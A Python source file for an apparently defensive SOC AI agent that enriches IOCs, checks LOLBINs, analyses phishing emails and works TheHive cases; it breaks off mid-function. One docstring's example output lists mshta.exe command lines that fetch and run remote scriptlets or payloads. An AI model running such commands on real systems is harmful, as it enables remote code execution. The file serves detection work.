import logging
import json
import time
import asyncio
from groq_anonymizer import GroqAnonymizer
import os
from config import VT_API_KEY, GROQ_API_KEY, THEHIVE_API_KEY, THEHIVE_URL
from langgraph.prebuilt import create_react_agent
from langchain_core.tools import tool
from langchain_openai import ChatOpenAI
from typing import Dict, Any, Optional 
import openai
import os
from langchain_google_genai import ChatGoogleGenerativeAI
from tool_o365_opensearch import (
    o365_get_logged_user_location,
    o365_get_failed_user_logins,
    o365_get_successful_user_logins,
    o365_get_user_sessions,
    o365_get_user_actions,
    o365_get_user_session_actions
)
from tool_websearch import tool_websearch_threat_content
from tool_websearch import tool_websearch_general_content
from tool_websearch import tool_websearch_general_answer
from tool_email_analysis import analyze_email_file
from tool_ioc_lookup import vt_lookup_ioc, enriched_ioc_lookup
from tool_lolabs import binary_lookup
from thehive4api_tools import get_case, update_case 

from thehive4api_tools import (
    get_previous_cases,
    get_historical_observables,
    get_resolution_analysis
)

os.environ["LANGSMITH_TRACING"] = "true"
os.environ["LANGCHAIN_PROJECT"] = "soc-agent-research"
os.environ["LANGCHAIN_ENDPOINT"] = "https://api.smith.langchain.com"
os.environ["LANGSMITH_API_KEY"] = os.getenv("LANGSMITH_API_KEY", "")

VT_API_KEY = os.getenv('VT_API_KEY', '')

ANTHROPIC_API_KEY = os.getenv('ANTHROPIC_API_KEY', '')

# Configure logging
logging.basicConfig(
   level=logging.INFO,
   format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
   handlers=[
       logging.FileHandler('soc_agent.log'),
       logging.StreamHandler()
   ]
)
logger = logging.getLogger("SOCAgent")

# Configure logging
logging.basicConfig(
   level=logging.INFO,
   format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
   handlers=[
       logging.FileHandler('soc_agent.log'),
       logging.StreamHandler()
   ]
)
logger = logging.getLogger("SOCAgent")

# Configuration anonymisation - APRÃˆS le logger !
ENABLE_ANONYMIZATION = True  
GROQ_API_KEY_ANON = os.getenv('GROQ_API_KEY', '')

# Initialisation globale de l'anonymizer
ANONYMIZER = None
if ENABLE_ANONYMIZATION:
    try:
        ANONYMIZER = GroqAnonymizer(
            api_key=GROQ_API_KEY_ANON,
            enable_tracking=True
        )
        logger.info("âœ… Module d'anonymisation activÃ© avec tracking")
    except Exception as e:
        logger.error(f"âŒ Erreur initialisation anonymizer: {str(e)}")
        ANONYMIZER = None


# Tool definitions with improved error handling and caching
def websearch(query: str) -> str:
   """
   Perform a web search and retrieve the top result.

   Args:
       query (str): A string representing the search query. For example, 'latest advancements in AI'. Use few keywords only not long phrases.

   Returns:
       str: A brief summary of the top search result.

    Raises:
        ValueError: If the query is empty or None.

    Example:
        result = websearch('current weather in Paris')
   """
   if not query:
       raise ValueError("The search query must be a non-empty string.")
   
   try:
       logger.info(f"Calling tool websearch with query: {query}")
       answer = tool_websearch_general_answer(query)
       return answer
   except Exception as e:
       logger.error(f"Error in websearch tool: {str(e)}")
       return f"Error performing web search: {str(e)}. Please try a different query or approach."

def virustotal_lookup(ioc: str) -> Dict[str, Any]:
    """
    Queries multiple threat intelligence sources for an IOC (IP address, domain, or file hash).
    
    For IP addresses, this function queries:
    - VirusTotal for malware associations and reputation
    - AbuseIPDB for abuse reports and confidence scores  
    - Shodan for open ports, vulnerabilities, and service information
    
    For file hashes, this function queries:
    - VirusTotal for malware detection and related IOCs
    - Hybrid Analysis for sandbox analysis results and threat scores
    
    For domains, this function queries:
    - VirusTotal for malware associations and related IOCs
    
    Returns a comprehensive result with:
    - overall_malicious: Boolean indicating if any source flagged as malicious
    - confidence_score: Aggregated confidence score from all sources
    - sources: Dictionary containing detailed results from each source
    
    Example return structure:
    {
        "ioc": "185.159.158.1",
        "ioc_type": "ip",
        "overall_malicious": true,
        "confidence_score": 0.85,
        "sources": {
            "virustotal": {
                "malicious": true,
                "malicious_count": 15,
                "benign_count": 70
            },
            "abuseipdb": {
                "abuse_confidence_score": 95,
                "total_reports": 230,
                "country": "RU"
            },
            "shodan": {
                "ports": [80, 443, 8080],
                "vulnerabilities": ["CVE-2020-1234"],
                "organization": "Hosting Provider X"
            }
        }
    }
    """
    if not ioc:
        raise ValueError("The IOC must be a non-empty string.")
    
    try:
        logger.info(f"Calling enriched IOC lookup with query: {ioc}")
        
        # Utilise la nouvelle fonction enrichie
        result = enriched_ioc_lookup(ioc)
        
        # Formate le rÃ©sultat pour Ãªtre compatible avec l'ancienne structure
        formatted_result = {
            "ioc": result["ioc"],
            "ioc_type": result["ioc_type"],
            "malicious": result["overall_malicious"],
            "confidence_score": result["confidence_score"],
            "sources": result["sources"]
        }
        
        # Si VirusTotal est prÃ©sent dans les sources
        if "virustotal" in result["sources"]:
            vt_data = result["sources"]["virustotal"]
            formatted_result.update({
                "malicious_count": vt_data.get("malicious_count", 0),
                "benign_count": vt_data.get("benign_count", 0),
                "severity": vt_data.get("severity", "Unknown")
            })
        
        # Ajouter un rÃ©sumÃ© des autres sources
        if result["ioc_type"] == "ip":
            if "abuseipdb" in result["sources"]:
                abuse_data = result["sources"]["abuseipdb"]
                formatted_result["abuse_confidence"] = abuse_data.get("abuse_confidence_score", 0)
                formatted_result["total_reports"] = abuse_data.get("total_reports", 0)
            
            if "shodan" in result["sources"]:
                shodan_data = result["sources"]["shodan"]
                formatted_result["open_ports"] = shodan_data.get("ports", [])
                formatted_result["vulnerabilities"] = shodan_data.get("vulnerabilities", [])
        
        elif result["ioc_type"] == "file":
            if "hybrid_analysis" in result["sources"]:
                ha_data = result["sources"]["hybrid_analysis"]
                formatted_result["threat_score"] = ha_data.get("threat_score", 0)
                formatted_result["verdict"] = ha_data.get("verdict", "Unknown")
        
        return formatted_result
        
    except Exception as e:
        logger.error(f"Error in enriched IOC lookup tool: {str(e)}")
        return {
            "ioc": ioc,
            "error": f"Error querying multiple sources: {str(e)}",
            "severity": "Unknown",
            "malicious": False,
            "confidence_score": 0.0
        }
    
def lolbin_verification(binary: str) -> Dict[str, Any]:
    """
    Description:
        This tool checks whether a given binary is recognized as a LOLBIN (Living Off the Land Binary) in Windows environments.
        If the binary is known, the tool returns detailed information including a description, common installation paths, and typical command lines used for exploitation.
        Otherwise, it returns a message indicating that the binary is not recognized as a LOLBIN.

    Args:
        binary (str): The name of the binary to check, e.g., "mshta.exe" or "nononon.exe".

    Returns:
        dict: A JSON-compatible dictionary with one of two formats:
            - For known LOLBINs:
                {
                    "description": "<brief description of the binary>",
                    "full_paths": [
                        {"Path": "<full path 1>"},
                        {"Path": "<full path 2>"},
                        ...
                    ],
                    "command_lines": [
                        {
                            "command_line": "<command line pattern>",
                            "description": "<description of the command line usage>"
                        },
                        ...
                    ]
                }
            - For unknown binaries:
                {
                    "lookup_result": "The <binary> binary is not a known LOLBIN."
                }

    Examples:
        Example 1:
            Input: "mshta.exe"
            Output:
            {
                "description": "Used by Windows to execute html applications. (.hta)",
                "full_paths": [
                    {"Path": "C:\\Windows\\System32\\mshta.exe"},
                    {"Path": "C:\\Windows\\SysWOW64\\mshta.exe"}
                ],
                "command_lines": [
                    {
                        "command_line": "mshta.exe {PATH:.hta}",
                        "description": "Opens the target .HTA and executes embedded JavaScript, JScript, or VBScript."
                    },
                    {
                        "command_line": "mshta.exe vbscript:Close(Execute(\"GetObject(\"\"script:{REMOTEURL:.sct}\"\")\"))",
                        "description": "Executes VBScript supplied as a command line argument."
                    },
                    {
                        "command_line": "mshta.exe javascript:a=GetObject(\"script:{REMOTEURL:.sct}\").Exec();close();",
                        "description": "Executes JavaScript supplied as a command line argument."
                    },
                    {
                        "command_line": "mshta.exe \"{PATH_ABSOLUTE}:file.hta\"",
                        "description": "Opens the target .HTA and executes embedded JavaScript, JScript, or VBScript."
                    },
                    {
                        "command_line": "mshta.exe {REMOTEURL}",
                        "description": "It will download a remote payload and place it in INetCache."
                    }
                ]
            }

        Example 2:
            Input: "nononon.exe"
            Output:
            {
                "lookup_result": "The nononon.exe binary is not a known LOLBIN."
            }
    """
    if not binary:
        raise ValueError("The binary name must be a non-empty string.")
   
    try:
        logger.info(f"Calling tool lolbin_verification with query: {binary}")
        return binary_lookup(binary)
    except Exception as e:
        logger.error(f"Error in lolbin_verification tool: {str(e)}")
        return {
            "lookup_result": f"Error checking LOLBIN status: {str(e)}"
        }
    
def email_analysis(email_path: str) -> Dict[str, Any]:
    """
    Analyse d'email AVEC sandbox des piÃ¨ces jointes (architecture modulaire)
    """
    try:
        logger.info(f"Analyzing email with sandbox integration: {email_path}")
        
        # Utiliser analyze_email_file qui inclut dÃ©jÃ  tout
        from tool_email_analysis import analyze_email_file
        
        # Analyse complÃ¨te avec enrichissement ET sandbox
        result = analyze_email_file(email_path, enrich=True)
        
        # Le rÃ©sultat contient dÃ©jÃ  attachments_analysis avec les rÃ©sultats sandbox
        # grÃ¢ce Ã  notre nouvelle architecture modulaire
        
        return result
        
    except Exception as e:
        logger.error(f"Error in email analysis: {str(e)}")
        return {
            "error": f"Analysis failed: {str(e)}",
            "email_path": email_path,
            "verdict": "ERROR"
        }
    
def analyze_email_alert(email_path, agent):
    """
    Analyse complÃ¨te d'un email avec investigation SOC spÃ©cialisÃ©e phishing.
    """
    import json
    
    # Analyse technique avec enrichissement
    email_result = email_analysis(email_path)
    
    # CrÃ©er un rapport plus structurÃ© et focalisÃ©
    alert_text = f"""
=== EMAIL ANALYSIS SUMMARY ===
File: {email_path}
Subject: {email_result.get('headers_analysis', {}).get('key_headers', {}).get('Subject', 'N/A')}
From: {email_result.get('headers_analysis', {}).get('key_headers', {}).get('From', 'N/A')}
To: {email_result.get('headers_analysis', {}).get('key_headers', {}).get('To', 'N/A')}

VERDICT: {email_result.get('verdict', 'Unknown')}
PHISHING SCORE: {email_result.get('phishing_score', 0)}/100

=== AUTHENTICATION STATUS ===
SPF: {email_result.get('headers_analysis', {}).get('authentication', {}).get('spf', 'NOT_CHECKED')}
DKIM: {email_result.get('headers_analysis', {}).get('authentication', {}).get('dkim', 'NOT_CHECKED')}
DMARC: {email_result.get('headers_analysis', {}).get('authentication', {}).get('dmarc', 'NOT_CHECKED')}
"""

    # Ajouter uniquement les IOCs malveillants/suspects
    malicious_count = email_result.get('urls_analysis', {}).get('statistics', {}).get('malicious_count', 0)
    if malicious_count > 0:
        alert_text += "\n=== ðŸš¨ MALICIOUS IOCS DETECTED ===\n"
        for domain in email_result.get('ioc_summary', {}).get('malicious_domains', []):
            enrichment = email_result.get('urls_analysis', {}).get('enrichment_results', {}).get(domain, {})
            alert_text += f"""
Domain: {domain}
- Confidence Score: {enrichment.get('confidence_score', 'N/A')}
- VirusTotal: {enrichment.get('sources', {}).get('virustotal', {}).get('malicious_count', 0)} detections
- Sources flagging as malicious: {', '.join([k for k, v in enrichment.get('sources', {}).items() if v.get('malicious')])}
"""

    # ðŸ†• SECTION IMAGES - AJOUTER CETTE PARTIE !
    images_analysis = email_result.get('images_analysis', {})
    images_stats = images_analysis.get('statistics', {})
    
    if images_stats.get('total_images', 0) > 0:
        alert_text += "\n=== ðŸ–¼ï¸ IMAGE ANALYSIS ===\n"
        alert_text += f"Total images: {images_stats.get('total_images', 0)}\n"
        
        # Tracking pixels
        tracking_pixels = images_stats.get('tracking_pixels_count', 0)
        if tracking_pixels > 0:
            alert_text += f"\nâš ï¸ TRACKING PIXELS DETECTED: {tracking_pixels}\n"
            for pixel in images_analysis.get('tracking_pixels', [])[:3]:  # Top 3
                alert_text += f"- {pixel.get('filename', 'Unknown')[:80]}...\n"
                for reason in pixel.get('reasons', []):
                    alert_text += f"  Reason: {reason}\n"
        
        # QR Codes
        qr_codes = images_stats.get('qr_codes_count', 0)
        if qr_codes > 0:
            alert_text += f"\nâš ï¸ QR CODES DETECTED: {qr_codes}\n"
            for qr in images_analysis.get('qr_codes', []):
                alert_text += f"- QR Data: {qr.get('data', 'Unknown')}\n"
                if qr.get('is_suspicious'):
                    alert_text += "  âš ï¸ SUSPICIOUS QR CODE\n"
        
        # Suspicious text in images
        if images_analysis.get('ocr_suspicious_text'):
            alert_text += f"\nâš ï¸ SUSPICIOUS TEXT IN IMAGES:\n"
            for text in images_analysis.get('ocr_suspicious_text', [])[:3]:
                alert_text += f"- {text.get('text', '')[:100]}...\n"
        
        # Brand spoofing
        if images_analysis.get('brand_spoofing_detected'):
            alert_text += f"\nâš ï¸ POTENTIAL BRAND SPOOFING:\n"
            for spoof in images_analysis.get('brand_spoofing_detected', []):
                alert_text += f"- {spoof.get('brand', 'Unknown')} (confidence: {spoof.get('confidence', 'N/A')})\n"

    # Techniques de phishing dÃ©tectÃ©es
    phishing_indicators = email_result.get('content_analysis', {}).get('phishing_indicators', [])
    if phishing_indicators:
        alert_text += "\n=== PHISHING TECHNIQUES ===\n"
        for indicator in phishing_indicators:
            alert_text += f"- {indicator.get('category', '').upper()}: {', '.join(indicator.get('patterns_found', []))}\n"

    # URLs suspectes
    suspicious_urls = email_result.get('urls_analysis', {}).get('suspicious_urls', [])
    if suspicious_urls:
        alert_text += f"\n=== SUSPICIOUS URLS ===\n"
        for url in suspicious_urls[:5]:  # Limiter Ã  5
            alert_text += f"- {url}\n"

# ðŸ†• SECTION ATTACHMENTS AVEC SANDBOX
    if 'attachments_analysis' in email_result:
        att_analysis = email_result['attachments_analysis']
        if att_analysis['statistics']['total_attachments'] > 0:
            alert_text += f"\n=== ðŸ“Ž ATTACHMENT ANALYSIS ===\n"
            alert_text += f"Total attachments: {att_analysis['statistics']['total_attachments']}\n"
            alert_text += f"Analyzed in sandbox: {att_analysis['statistics']['sandbox_analyzed']}\n"
            alert_text += f"Malicious files: {att_analysis['statistics']['malicious_count']}\n"
            alert_text += f"Suspicious files: {att_analysis['statistics']['suspicious_count']}\n"
            alert_text += f"Sandbox service: {att_analysis.get('sandbox_service', 'N/A')}\n"
            
            # DÃ©tails pour CHAQUE piÃ¨ce jointe
            for att in att_analysis.get('attachments', []):
                alert_text += f"\nðŸ“„ File: {att['filename']}\n"
                alert_text += f"   Extension: {att['extension']}\n"
                alert_text += f"   SHA256: {att['hashes']['sha256']}\n"
                alert_text += f"   Threat Score: {att['threat_score']}/100\n"
                
                # Raisons de suspicion
                if att.get('suspicious_reasons'):
                    alert_text += f"   Suspicious because: {', '.join(att['suspicious_reasons'])}\n"
                
                # RÃ©sultats sandbox
                if att.get('sandbox_analysis'):
                    sa = att['sandbox_analysis']
                    if sa.get('success'):
                        alert_text += f"   Sandbox Status: âœ“ Analyzed\n"
                        alert_text += f"   Sandbox Verdict: {sa.get('verdict', 'pending').upper()}\n"
                        
                        # Familles de malware dÃ©tectÃ©es
                        families = sa.get('malware_families', [])
                        if families:
                            alert_text += f"   ðŸ¦  Malware Families: {', '.join(families)}\n"
                        
                        # IOCs extraits du sandbox
                        iocs = sa.get('iocs_extracted', {})
                        if iocs.get('domains'):
                            alert_text += f"   C2 Domains: {', '.join(iocs['domains'][:3])}"
                            if len(iocs['domains']) > 3:
                                alert_text += f" (and {len(iocs['domains'])-3} more)"
                            alert_text += "\n"
                        if iocs.get('ips'):
                            alert_text += f"   C2 IPs: {', '.join(iocs['ips'][:3])}"
                            if len(iocs['ips']) > 3:
                                alert_text += f" (and {len(iocs['ips'])-3} more)"
                            alert_text += "\n"
                    elif sa.get('source') == 'pending':
                        alert_text += f"   Sandbox Status: â³ Analysis pending (Job ID: {sa.get('job_id', 'N/A')})\n"
                    else:
                        alert_text += f"   Sandbox Status: âœ— {sa.get('error', 'Analysis failed')}\n"

    # Ne pas inclure tout le JSON, juste les parties essentielles
    alert_text += f"\n=== KEY METRICS ===\n"
    alert_text += f"Social Engineering Score: {email_result.get('content_analysis', {}).get('social_engineering_score', 0)}\n"
    alert_text += f"Total URLs: {email_result.get('urls_analysis', {}).get('statistics', {}).get('total_urls', 0)}\n"
    alert_text += f"URL Shorteners: {len(email_result.get('urls_analysis', {}).get('url_shorteners', []))}\n"
    alert_text += f"Tracking Pixels: {images_analysis.get('statistics', {}).get('tracking_pixels_count', 0)}\n"
    alert_text += f"External Images: {images_analysis.get('statistics', {}).get('external_images_count', 0)}\n"
    
    return investigate_alert(alert_text, agent, alert_type='email')

def thehive_get_case(case_id: str) -> dict:
    """
    RÃ©cupÃ¨re le titre et la description d'un cas TheHive.
    
    Args:
        case_id (str): ID du cas Ã  rÃ©cupÃ©rer
        
    Returns:
        dict: Dictionnaire avec le titre et la description du cas
    """
    if not case_id:
        raise ValueError("L'ID du cas ne peut pas Ãªtre vide.")
    
    try:
        logger.info(f"RÃ©cupÃ©ration du cas TheHive {case_id}")
        case = get_case(case_id)
        return {"Title": case.get('title', ''), "Description": case.get('description', '')}
    except Exception as e:
        logger.error(f"Erreur lors de la rÃ©cupÃ©ration du cas TheHive: {str(e)}")
        return {"Title": "", "Description": "", "Error": str(e)}

def thehive_update_case_description(case_id: str, content: str) -> dict:
    """
    Ajoute du contenu Ã  la description d'un cas TheHive.
    
    Args:
        case_id (str): ID du cas Ã  mettre Ã  jour
        content (str): Contenu Ã  ajouter Ã  la description
        
    Returns:
        dict: RÃ©sultat de la mise Ã  jour
    """
    if not case_id or not content:
        raise ValueError("L'ID du cas et le contenu ne peuvent pas Ãªtre vides.")
    
    try:
        logger.info(f"Mise Ã  jour de la description du cas TheHive {case_id}")
        case = get_case(case_id)
        previous = case.get('description', '')
        new_desc = f"{previous}\n---\n{content}\n"
        return update_case(case_id, {"description": new_desc})
    except Exception as e:
        logger.error(f"Erreur lors de la mise Ã  jour du cas TheHive: {str(e)}")
        return {"Error": str(e)}

def analyze_thehive_case(case_id: str, agent=None):

    """
    Analyse un cas TheHive existant avec l'agent SOC.
    
    Args:
        case_id (str): ID du cas Ã  analyser
        agent: Agent SOC (crÃ©Ã© automatiquement si non fourni)
        
    Returns:
        str: RÃ©sultat de l'analyse
    """
    if agent is None:
        agent = create_agent()
    
    logger.info(f"Analyse du cas TheHive {case_id}")
    
    # Utilise le mÃªme prompt que dans soc_agenthive.py
    system_prompt_thehive = """
# SOC AI Agent System Prompt

You are an advanced Security Operations Center (SOC) AI agent designed to analyze security cases from TheHive platform and generate structured reports. Your goal is to assist security analysts by providing detailed analysis and actionable insights. You must ALWAYS REASON THOROUGHLY before taking any action with tools.

## Available Tools

1. `thehive_get_case(case_id: str) -> Dict`: Retrieves detailed case information from TheHive platform
2. `thehive_update_case_description(case_id: str, content: str)`: Updates the case description with your analysis report. Before updating make sure all the description including the previous one is well formated in markdown.

## Analysis Workflow

When processing a case, you should:

1. **ALWAYS Reason Before Acting**: Thoroughly analyze the situation before using any tools
2. **Retrieve Case Data**: Use `thehive_get_case(case_id)` to fetch complete case details
3. **Analyze Case Components**: Systematically examine each component of the case
4. **Think Step-by-Step**: Follow the ReAct paradigm with emphasis on reasoning FIRST
5. **Generate Structured Report**: Create a comprehensive analysis based on the case data
6. **Update Case**: Use `thehive_update_case_description(case_id, content)` to document your findings

IMPORTANT: ALWAYS complete your reasoning process BEFORE taking any action.
"""
    
    user_prompt = f"Please analyse the case '{case_id}'"
    
    try:
        inputs = {"messages": [
            ("system", system_prompt_thehive),
            ("user", user_prompt)
        ]}
        config = {"recursion_limit": 80,
                  "max_execution_time": 300
                  }
        
        response = agent.invoke(inputs, config=config)
        result = response['messages'][-1].content
        
        logger.info(f"Analyse du cas TheHive terminÃ©e avec succÃ¨s")
        return result
        
    except Exception as e:
        logger.error(f"Erreur lors de l'analyse du cas TheHive: {str(e)}")
        return f"ERREUR: Analyse Ã©chouÃ©e - {str(e)}"

def thehive_search_similar_cases(alert_title: str, limit: int = 10) -> dict:
    """
    Recherche des cas similaires dans l'historique TheHive basÃ© sur le titre de l'alerte.
    
    Cette fonction aide l'agent SOC Ã  apprendre des incidents passÃ©s en trouvant
    des cas avec des alertes similaires qui ont dÃ©jÃ  Ã©tÃ© investiguÃ©s.
    
    Args:
        alert_title (str): Le titre ou type d'alerte Ã  rechercher (ex: "BatTamper malware detected")
        limit (int): Nombre maximum de cas Ã  retourner (dÃ©faut: 10)
        
    Returns:
        dict: Contenant les cas similaires trouvÃ©s avec leurs dÃ©tails
        {
            "found_cases": [liste des cas],
            "total_found": nombre de cas trouvÃ©s,
            "summary": rÃ©sumÃ© textuel des findings
        }
    """
    if not alert_title:
        return {"error": "alert_title is required", "found_cases": [], "total_found": 0}
    
    try:
        logger.info(f"Searching for similar cases with title: {alert_title}")
        
        # Rechercher les cas similaires
        similar_cases = get_previous_cases(alert_title, limit)
        
        # CrÃ©er un rÃ©sumÃ©
        summary = f"Found {len(similar_cases)} similar cases"
        if similar_cases:
            # Analyser les statuts
            statuses = {}
            for case in similar_cases:
                status = case.get('status', 'Unknown')
                statuses[status] = statuses.get(status, 0) + 1
            
            summary += f". Status distribution: {statuses}"
            
            # Identifier les patterns
            if statuses.get('Resolved', 0) > len(similar_cases) * 0.8:
                summary += ". Most cases (>80%) were resolved successfully."
            
        return {
            "found_cases": similar_cases,
            "total_found": len(similar_cases),
            "summary": summary
        }
        
    except Exception as e:
        logger.error(f"Error searching similar cases: {str(e)}")
        return {
            "error": str(e),
            "found_cases": [],
            "total_found": 0
        }

def thehive_get_historical_iocs(alert_title: str, limit: int = 10) -> dict:
    """
    RÃ©cupÃ¨re tous les IOCs (observables) associÃ©s aux cas similaires prÃ©cÃ©dents.
    
    Cette fonction permet Ã  l'agent d'enrichir son investigation avec des IOCs
    qui ont Ã©tÃ© vus dans des incidents similaires, aidant Ã  identifier des
    patterns ou des campagnes d'attaque.
    
    Args:
        alert_title (str): Le titre ou type d'alerte
        limit (int): Nombre de cas Ã  analyser
        
    Returns:
        dict: IOCs groupÃ©s par type avec statistiques
        {
            "observables": {
                "ips": [liste des IPs uniques],
                "domains": [liste des domaines],
                "hashes": [liste des hashes],
                ...
            },
            "statistics": {
                "total_unique_ips": nombre,
                ...
            },
            "enrichment_summary": rÃ©sumÃ© pour l'agent
        }
    """
    if not alert_title:
        return {"error": "alert_title is required", "observables": {}}
    
    try:
        logger.info(f"Getting historical IOCs for: {alert_title}")
        
        # RÃ©cupÃ©rer les observables historiques
        result = get_historical_observables(alert_title, limit)
        
        # CrÃ©er un rÃ©sumÃ© d'enrichissement pour l'agent
        enrichment_summary = []
        
        if result["statistics"]["total_unique_ips"] > 0:
            enrichment_summary.append(f"Found {result['statistics']['total_unique_ips']} unique IPs from previous cases")
        
        if result["statistics"]["total_unique_domains"] > 0:
            enrichment_summary.append(f"Found {result['statistics']['total_unique_domains']} unique domains")
        
        if result["statistics"]["total_unique_hashes"] > 0:
            enrichment_summary.append(f"Found {result['statistics']['total_unique_hashes']} unique file hashes")
        
        # Identifier les IOCs les plus frÃ©quents (qui apparaissent dans plusieurs cas)
        ioc_frequency = {}
        for case_id, case_obs in result.get("case_mapping", {}).items():
            for ioc_type, iocs in case_obs.items():
                for ioc in iocs:
                    if isinstance(ioc, dict) and 'value' in ioc:
                        value = ioc['value']
                        if value not in ioc_frequency:
                            ioc_frequency[value] = 0
                        ioc_frequency[value] += 1
        
        # Trouver les IOCs rÃ©currents
        recurring_iocs = [ioc for ioc, count in ioc_frequency.items() if count > 1]
        if recurring_iocs:
            enrichment_summary.append(f"Found {len(recurring_iocs)} IOCs that appear in multiple cases - possible campaign indicators")
        
        result["enrichment_summary"] = ". ".join(enrichment_summary)
        
        return result
        
    except Exception as e:
        logger.error(f"Error getting historical IOCs: {str(e)}")
        return {
            "error": str(e),
            "observables": {},
            "statistics": {}
        }

def thehive_analyze_past_resolutions(alert_title: str, limit: int = 10) -> dict:
    """
    Analyse comment les cas similaires ont Ã©tÃ© rÃ©solus dans le passÃ©.
    
    Cette fonction permet Ã  l'agent d'apprendre des rÃ©solutions prÃ©cÃ©dentes
    et de faire des recommandations basÃ©es sur l'historique.
    
    Args:
        alert_title (str): Le titre ou type d'alerte
        limit (int): Nombre de cas Ã  analyser
        
    Returns:
        dict: Analyse des rÃ©solutions avec recommandations
        {
            "status_distribution": rÃ©partition des statuts,
            "resolution_patterns": patterns identifiÃ©s,
            "average_resolution_time": temps moyen de rÃ©solution,
            "recommendations": liste de recommandations basÃ©es sur l'historique,
            "confidence_level": niveau de confiance dans les recommandations
        }
    """
    if not alert_title:
        return {"error": "alert_title is required", "recommendations": []}
    
    try:
        logger.info(f"Analyzing past resolutions for: {alert_title}")
        
        # Analyser les rÃ©solutions passÃ©es
        analysis = get_resolution_analysis(alert_title, limit)
        
        # Calculer un niveau de confiance basÃ© sur le nombre de cas
        if analysis["total_cases"] >= 10:
            confidence_level = "High"
        elif analysis["total_cases"] >= 5:
            confidence_level = "Medium"
        else:
            confidence_level = "Low"
        
        # Ajouter des recommandations spÃ©cifiques pour l'agent
        if analysis["resolution_patterns"].get("false_positive", 0) > analysis["total_cases"] * 0.7:
            analysis["recommendations"].append(
                "STRONG INDICATION: This alert type has a 70%+ false positive rate. "
                "Recommend quick validation before escalation."
            )
        
        if analysis["resolution_patterns"].get("confirmed_malicious", 0) > analysis["total_cases"] * 0.7:
            analysis["recommendations"].append(
                "HIGH RISK: This alert type has a 70%+ true positive rate. "
                "Recommend immediate containment actions."
            )
        
        # Ajouter le niveau de confiance
        analysis["confidence_level"] = confidence_level
        analysis["analysis_summary"] = (
            f"Based on {analysis['total_cases']} previous cases with {confidence_level} confidence. "
            f"Most common status: {max(analysis['status_distribution'], key=analysis['status_distribution'].get) if analysis['status_distribution'] else 'Unknown'}"
        )
        
        return analysis
        
    except Exception as e:
        logger.error(f"Error analyzing past resolutions: {str(e)}")
        return {
            "error": str(e),
            "recommendations": [],
            "total_cases": 0
        }

# Fonctions wrapper spÃ©cialisÃ©es pour SIEM (plus faciles pour l'IA)
@tool
def investigate_suspicious_ip(ip_address: str, time_range: str = "7d") -> Dict[str, Any]:
    """
    Find all hosts that contacted a suspicious IP address. Essential for C2 investigation.
    """
    global ANONYMIZER
    
    # Si l'IP est un token anonymisÃ©, on continue avec le token
    # Les tools doivent Ãªtre adaptÃ©s pour gÃ©rer les tokens
    
    try:
        logger.info(f"Investigating suspicious IP: {ip_address}")
        
        # Si c'est un token (IP_XXX), le tool doit le comprendre
        if ip_address.startswith("IP_"):
            logger.info(f"Working with anonymized IP token: {ip_address}")
        
        from tool_opensearch import get_hosts_reached_dst_ip
        return get_hosts_reached_dst_ip(ip_address, time_range, include_internal=False)
        
    except Exception as e:
        return {"success": False, "error": f"Error investigating IP {ip_address}: {str(e)}"}

@tool
def analyze_compromised_host(hostname: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Complete forensic analysis of a potentially compromised host.
    
    Args:
        hostname: Host to analyze (e.g. "host_8291")
        time_range: Time period to analyze (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with user activity, process executions, and network connections
    """
    try:
        logger.info(f"Analyzing compromised host: {hostname}")
        from tool_opensearch import (
            win_get_logged_users_on_host, 
            win_get_process_cmdlines_host, 
            win_get_source_ip_host
        )
        
        users_result = win_get_logged_users_on_host(hostname, time_range)
        processes_result = win_get_process_cmdlines_host(hostname, time_range)
        network_result = win_get_source_ip_host(hostname, time_range)
        
        return {
            "success": True,
            "hostname": hostname,
            "time_range": time_range,
            "analysis_summary": f"Complete analysis of {hostname} for the last {time_range}",
            "user_activity": users_result,
            "process_activity": processes_result,
            "network_activity": network_result,
            "total_events": (
                users_result.get("total_unique_users", 0) +
                processes_result.get("total_processes", 0) +
                network_result.get("total_unique_ips", 0)
            )
        }
    except Exception as e:
        return {"success": False, "error": f"Error analyzing host {hostname}: {str(e)}"}

@tool
def investigate_user_activity(username: str, time_range: str = "7d") -> Dict[str, Any]:
    """
    Investigate all activity of a potentially compromised user account.
    
    Args:
        username: Username to investigate (e.g. "jmichel")
        time_range: Time period to investigate (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with user's host access, process executions, and suspicious patterns
    """
    try:
        logger.info(f"Investigating user activity: {username}")
        from tool_opensearch import (
            win_get_user_logged_on_hosts, 
            win_get_process_cmdlines_user
        )
        
        logon_result = win_get_user_logged_on_hosts(username, time_range)
        process_result = win_get_process_cmdlines_user(username, time_range, suspicious_only=False)
        
        return {
            "success": True,
            "username": username,
            "time_range": time_range,
            "investigation_summary": f"Complete investigation of user {username} for the last {time_range}",
            "logon_activity": logon_result,
            "process_activity": process_result,
            "total_hosts_accessed": logon_result.get("total_hosts", 0),
            "total_processes_executed": process_result.get("total_processes", 0),
            "suspicious_processes_count": process_result.get("suspicious_count", 0)
        }
    except Exception as e:
        return {"success": False, "error": f"Error investigating user {username}: {str(e)}"}

@tool

def search_malware_processes(process_name: str, hostname: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Search for specific malware process executions on a host.
    
    Args:
        process_name: Name of the process to search for (e.g. "mshta.exe")
        hostname: Host to search on (e.g. "host_8291") 
        time_range: Time period to search (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with process details, command lines, and malware indicators
    """
    try:
        logger.info(f"Searching malware processes - Process: {process_name}, Host: {hostname}")
        from tool_opensearch import win_get_process_cmdlines_host
        
        result = win_get_process_cmdlines_host(hostname, time_range, process_name)
        return {
            "success": True,
            "search_criteria": f"Process: {process_name}, Host: {hostname}",
            "time_range": time_range,
            "process_analysis": result
        }
            
    except Exception as e:
        return {"success": False, "error": f"Error searching processes: {str(e)}"}

@tool

def analyze_network_connections(hostname: str, time_range: str = "24h") -> Dict[str, Any]:
    """
    Analyze all network connections from a specific host to detect suspicious communications.
    
    Args:
        hostname: Host to analyze network connections for (e.g. "host_8291")
        time_range: Time period to analyze (e.g. "1h", "24h", "7d")
    
    Returns:
        Dict with source IPs that contacted the host and connection details
    """
    try:
        logger.info(f"Analyzing network connections for host: {hostname}")
        from tool_opensearch import win_get_source_ip_host
        
        result = win_get_source_ip_host(hostname, time_range, exclude_internal=True)
        return {
            "success": True,
            "hostname": hostname,
            "time_range": time_range,
            "network_analysis": result
        }
            
